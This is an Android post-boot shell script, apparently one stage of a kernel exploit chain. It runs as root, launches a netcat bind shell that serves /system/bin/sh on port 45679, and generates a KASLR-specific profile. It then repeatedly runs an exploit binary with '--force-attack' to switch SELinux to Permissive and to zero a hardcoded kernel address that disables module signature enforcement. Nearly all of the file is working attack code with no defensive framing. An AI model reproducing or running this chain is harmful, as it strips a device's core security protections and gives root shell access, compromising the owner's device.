#!/system/bin/sh
# On-device post-boot recovery. Invoked by the DirtyFrag init-hook shellcode:
#   /system/bin/sh /data/local/tmp/rw/boot_w1.sh <16-hex _text>
# Runs as uid=0 in u:r:shell:s0 (after init -> shell domain transition).
# 1) starts the 45679 bind shell listener (also for manual fallback/debug)
# 2) builds the image-alias profile for the current boot from the template
# 3) runs ghostlock.bin --w1-only until SELinux is Permissive (exits after W1)
# 4) runs ghostlock.bin --zero-only (nominal sig_enforce addr) to clear sig_enforce

PATH=/system/bin:/system/xbin:/vendor/bin
R=/data/local/tmp/rw
LOG=$R/boot_w1.log
BIN=$R/ghostlock.bin
PROF=$R/profile_imgalias.bin
ZERO_NOMINAL=0xffffffc0830b7708
T="$1"

exec >>"$LOG" 2>&1
echo "=== boot_w1 start $(date) pid=$$ uid=$(id -u) text=$T ==="
rm -f "$R"/w1_run_*.log "$R"/w1c_run_*.log
# All runtime files stay under $R.

# Start bind shell listener for 45679 (usable even under Enforcing)
( /system/bin/toybox nc -s 127.0.0.1 -p 45679 -L /system/bin/sh -i </dev/null >/dev/null 2>&1 ) &
echo "bind shell 45679 started"

case "$T" in
  [0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F][0-9a-fA-F]) ;;
  *) echo "invalid _text argument: $T"; exit 2 ;;
esac
if [ "$T" = "0000000000000000" ]; then
  echo "invalid _text (zeros; kptr_restrict/kallsyms read failed)"
  exit 2
fi
echo "$T" > "$R/kt"

if [ ! -x "$BIN" ]; then
  echo "missing $BIN"
  echo "unknown" > "$R/boot_w1.status"
  echo "unknown" > "$R/sig.status"
  exit 3
fi

# Build image-alias profile for this boot (only kernel_phys_load changes).
# Always remove the old file first: a stale profile from another boot carries
# the wrong KASLR load and makes the exploit write to the wrong address.
if [ -x "$R/mkw1profile" ] && [ -f "$R/profile_template.bin" ]; then
  rm -f "$PROF"
  "$R/mkw1profile" "$T" "$R/profile_template.bin" "$PROF"
  mrc=$?
  echo "mkw1profile rc=$mrc"
  if [ "$mrc" -ne 0 ] || [ ! -s "$PROF" ]; then
    echo "FATAL: profile generation failed; refusing to run ghostlock.bin with stale profile"
    echo "unknown" > "$R/boot_w1.status"
    echo "unknown" > "$R/sig.status"
    exit 4
  fi
else
  echo "FATAL: mkw1profile or template missing"
  echo "unknown" > "$R/boot_w1.status"
  echo "unknown" > "$R/sig.status"
  exit 4
fi

# Phase 1: SELinux Permissive. --w1-only exits immediately after W1 success,
# so no W1b / W2 follow-up can run and no external kill is needed.
if [ "$(getenforce 2>/dev/null)" = "Permissive" ]; then
  echo "SELinux already Permissive; skipping W1"
else
  cd "$R" || exit 3
  attempt=1
  max_attempts=20
  while [ "$attempt" -le "$max_attempts" ]; do
    [ "$(getenforce 2>/dev/null)" = "Permissive" ] && break
    runlog="$R/w1_run_$attempt.log"
    echo "=== W1 attempt $attempt/$max_attempts $(date) ==="
    rm -f "$runlog"
    timeout 120 "$BIN" --load-prebuilt-profile "$PROF" --force-attack --w1-only \
      >"$runlog" 2>&1 &
    gp=$!
    wait "$gp" 2>/dev/null
    rc=$?
    en=$(getenforce 2>/dev/null)
    echo "attempt $attempt finished rc=$rc enforce=$en"
    tail -n 15 "$runlog"
    [ "$en" = "Permissive" ] && break
    sleep 1
    attempt=$((attempt + 1))
  done
fi

# Phase 2: clear sig_enforce via --zero-only (requires Permissive)
if [ "$(getenforce 2>/dev/null)" = "Permissive" ]; then
  zattempt=1
  zmax=20
  zok=0
  while [ "$zattempt" -le "$zmax" ]; do
    sigval=$(cat /sys/module/module/parameters/sig_enforce 2>/dev/null)
    if [ "$sigval" = "N" ] || [ "$sigval" = "0" ]; then
      zok=1
      echo "sig_enforce already clear ($sigval); skipping W1c"
      break
    fi
    zlog="$R/w1c_run_$zattempt.log"
    echo "=== W1c attempt $zattempt/$zmax $(date) ==="
    rm -f "$zlog"
    timeout 120 "$BIN" --load-prebuilt-profile "$PROF" --force-attack \
      --zero-only "$ZERO_NOMINAL" >"$zlog" 2>&1 &
    zp=$!
    wait "$zp" 2>/dev/null
    zrc=$?
    sigval=$(cat /sys/module/module/parameters/sig_enforce 2>/dev/null)
    [ -n "$sigval" ] || sigval=unknown
    echo "W1c attempt $zattempt finished rc=$zrc sig_enforce=$sigval"
    tail -n 15 "$zlog"
    if [ "$sigval" = "N" ] || [ "$sigval" = "0" ]; then
      zok=1
      break
    fi
    sleep 1
    zattempt=$((zattempt + 1))
  done
  echo "sig_enforce clear done ok=$zok sig_enforce=$sigval"
  echo "$sigval" > "$R/sig.status"
else
  echo "SELinux not Permissive; skipping W1c"
  echo "unknown" > "$R/sig.status"
fi

en=$(getenforce 2>/dev/null)
echo "=== boot_w1 done enforce=$en $(date) ==="
echo "$en" > "$R/boot_w1.status"
exit 0
